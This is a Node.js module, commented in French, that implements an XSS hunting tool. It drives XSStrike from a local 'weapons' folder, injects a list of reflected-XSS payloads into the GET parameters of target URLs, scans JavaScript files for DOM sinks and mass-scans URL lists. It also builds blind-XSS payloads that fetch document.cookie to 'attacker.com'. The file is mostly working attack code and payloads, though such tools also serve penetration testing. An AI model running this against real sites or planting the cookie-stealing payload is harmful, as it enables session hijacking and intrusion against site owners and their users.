const { spawn } = require('child_process');
const fs = require('fs');
const path = require('path');
const axios = require('axios');

/**
 * XSS Hunter - Recherche XSS réfléchi, stocké, DOM
 * Intégration XSStrike, payload generation, blind XSS
 */
class XSSHunter {
  constructor(outputDir = './output/xss') {
    this.outputDir = outputDir;
    if (!fs.existsSync(outputDir)) fs.mkdirSync(outputDir, { recursive: true });
    this.xsstrikePath = '/home/mass/pentest/omni/weapons/XSStrike/xsstrike.py';
  }

  spawnCmd(cmd, timeoutMin = 10) {
    return new Promise((resolve) => {
      const proc = spawn(cmd, { shell: true, stdio: ['ignore', 'pipe', 'pipe'] });
      let out = '', err = '', killed = false;
      const timer = setTimeout(() => { killed = true; proc.kill('SIGKILL'); resolve({ stdout: out, stderr: err, killed: true }); }, timeoutMin * 60 * 1000);
      proc.stdout.on('data', d => out += d.toString());
      proc.stderr.on('data', d => err += d.toString());
      proc.on('close', () => { if (!killed) clearTimeout(timer); resolve({ stdout: out, stderr: err }); });
    });
  }

  async scanSingle(url, crawl = false, blindPayload = null) {
    const W = path.join(this.outputDir, 'xss_' + Date.now().toString(36));
    fs.mkdirSync(W, { recursive: true });
    const results = { url, findings: [], blind: [], timestamp: Date.now() };

    // 1. XSStrike scan
    if (fs.existsSync(this.xsstrikePath)) {
      const crawlFlag = crawl ? '--crawl' : '';
      const blindFlag = blindPayload ? `--blind ${blindPayload}` : '';
      const xsstrike = await this.spawnCmd(`python3 ${this.xsstrikePath} -u "${url}" ${crawlFlag} ${blindFlag} --skip --json 2>/dev/null`, 10);
      try {
        const parsed = JSON.parse(xsstrike.stdout);
        results.findings = Array.isArray(parsed) ? parsed : [parsed];
      } catch (e) {
        // Fallback: parse text output
        const matches = xsstrike.stdout.match(/\[.*\].*Vulnerable.*\n/g);
        if (matches) {
          results.findings = matches.map(m => ({ type: 'reflected', evidence: m.trim() }));
        }
      }
      // Save raw output
      fs.writeFileSync(path.join(W, 'xsstrike_raw.txt'), xsstrike.stdout);
    }

    // 2. Manual reflected XSS check sur params GET
    const parsed = new URL(url);
    const payloads = [
      '<script>alert("OMNI-XSS")</script>',
      '\"><img src=x onerror=alert("OMNI")>',
      "';alert('OMNI')//",
      '<svg onload=alert("OMNI")>',
      'javascript:alert("OMNI")',
      '\"><body onload=alert("OMNI")>',
      '<iframe src=javascript:alert("OMNI")>',
      '%3Cscript%3Ealert%28%22OMNI%22%29%3C%2Fscript%3E'
    ];

    const paramChecks = [];
    for (const [key, val] of parsed.searchParams) {
      for (const payload of payloads) {
        const testUrl = new URL(url);
        testUrl.searchParams.set(key, payload);
        try {
          const res = await axios.get(testUrl.toString(), { timeout: 8000, validateStatus: () => true });
          const body = res.data || '';
          if (typeof body === 'string') {
            // Le payload est re-encodé par URLSearchParams → la réflexion peut être
            // brute, échappée (sans guillemets) ou multi-encodée. On décode le body
            // à tous les niveaux et on cherche le payload à chaque profondeur.
            const variants = [payload, payload.replace(/"/g, '').replace(/'/g, '')];
            let cursors = [body], seen = new Set([body]);
            let hit = null;
            for (let d = 0; d < 4 && !hit; d++) {
              for (const c of cursors) {
                if (variants.some(v => c.includes(v))) { hit = d; break; }
              }
              if (hit !== null) break;
              const decoded = cursors.map(c => { try { return decodeURIComponent(c); } catch(e) { return null; } }).filter(Boolean);
              const next = [];
              for (const c of decoded) if (!seen.has(c)) { seen.add(c); next.push(c); }
              if (!next.length) break;
              cursors = next;
            }
            if (hit !== null) {
              paramChecks.push({ parameter: key, payload, confirmed: true, type: 'reflected', reflectedAs: hit === 0 ? 'raw' : 'decoded' + hit });
            }
          }
        } catch (e) {}
      }
    }
    results.manual = paramChecks;

    // 3. DOM XSS detection via headless (if puppeteer available)
    // Simplified: check for common DOM sinks in JS files
    try {
      const jsFiles = await this.extractJSFiles(url);
      const domSinks = [];
      for (const jsUrl of jsFiles) {
        try {
          const res = await axios.get(jsUrl, { timeout: 5000 });
          const js = res.data;
          const sinks = ['document.write', 'innerHTML', 'outerHTML', 'eval(', 'setTimeout(', 'location.href', 'location.replace', 'location.assign', 'document.location'];
          for (const sink of sinks) {
            if (js.includes(sink)) domSinks.push({ file: jsUrl, sink });
          }
        } catch (e) {}
      }
      results.domSinks = domSinks;
    } catch (e) {}

    // 4. Blind XSS payload generation
    results.blindPayloads = payloads.map(p => `<script>fetch('${blindPayload || 'http://attacker.com/x?c='}'+document.cookie)</script>`);

    const rf = path.join(W, 'xss_report.json');
    fs.writeFileSync(rf, JSON.stringify(results, null, 2));
    return { ...results, report: rf };
  }

  async massScan(urlsFile, blindPayload = null) {
    const urls = fs.readFileSync(urlsFile, 'utf8').split('\n').map(l => l.trim()).filter(l => l.startsWith('http'));
    const allFindings = [];
    for (const url of urls.slice(0, 100)) {
      try {
        const r = await this.scanSingle(url, false, blindPayload);
        if (r.findings.length || (r.manual && r.manual.length)) {
          allFindings.push({ url, findings: r.findings, manual: r.manual });
        }
      } catch (e) {}
    }
    return allFindings;
  }

  async extractJSFiles(url) {
    try {
      const res = await axios.get(url, { timeout: 8000 });
      const html = res.data;
      const matches = html.match(/<script[^>]+src=["']([^"']+)["'][^>]*>/gi) || [];
      return matches.map(m => {
        const src = m.match(/src=["']([^"']+)["']/);
        return src ? (src[1].startsWith('http') ? src[1] : new URL(src[1], url).href) : null;
      }).filter(Boolean);
    } catch (e) { return []; }
  }
}

module.exports = XSSHunter;
